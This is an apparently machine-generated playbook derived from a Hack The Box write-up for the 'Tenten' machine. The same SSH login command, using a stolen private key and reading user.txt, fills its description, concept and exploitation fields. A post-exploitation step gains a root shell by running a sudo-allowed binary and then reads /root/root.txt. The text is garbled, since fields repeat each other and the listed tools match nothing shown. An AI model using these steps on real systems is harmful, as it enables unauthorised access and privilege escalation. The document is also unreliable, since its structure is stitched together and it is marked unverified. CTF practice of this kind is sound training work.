# Write Up Tenten

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-34014E3AFA7CC40B`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Tenten/IceL0rd-Tenten.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Tenten/IceL0rd-Tenten.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

ssh -i id_rsa takis@{target_ip} whoami && ifconfig && cat user.txt; echo

## Concept

ssh -i id_rsa takis@{target_ip} whoami && ifconfig && cat user.txt; echo

## Objective

Reproduce the documented solution for Write Up Tenten and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Post-Exploitation

## Tools

nmap, gobuster, wget, python, file, steghide, john

## Phases

### exploitation: Exploitation

ssh -i id_rsa takis@{target_ip} whoami && ifconfig && cat user.txt; echo

### exploitation: Post-Exploitation

I checked what I can execute as root user. sudo -l Since we don ’ t have the password of the user, I focused myself on /bin/fuckin The file reveals that we just can do /bin/bash. sudo /bin/fuckin /bin/bash whoami && ifconfig && cat /root/root.txt; echo

**Expected:** reveals that we just can do /bin/bash.

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Tenten/IceL0rd-Tenten.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Tenten/IceL0rd-Tenten.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
